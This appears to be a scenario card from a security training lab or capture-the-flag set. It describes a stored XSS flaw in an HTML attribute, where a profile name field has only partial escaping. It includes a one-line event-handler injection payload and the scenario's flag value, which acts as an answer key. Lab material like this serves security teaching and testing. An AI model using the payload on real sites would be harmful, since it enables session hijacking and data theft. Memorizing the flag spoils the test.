# Scenario 021 — Stored XSS in profile name (HTML attribute context)

**Port:** 8021 · **Difficulty:** medium · **Mode:** white-box · **Vuln:** XSS-S-ATTR

Quotes are escaped but not the rest. Break out via single-quote alternative or unescaped >:
`/profile?name=x autofocus onfocus=fetch('/admin/exfil')`

## Flag
`FLAG{b024b2e720122e0a8816bfce98120092}`
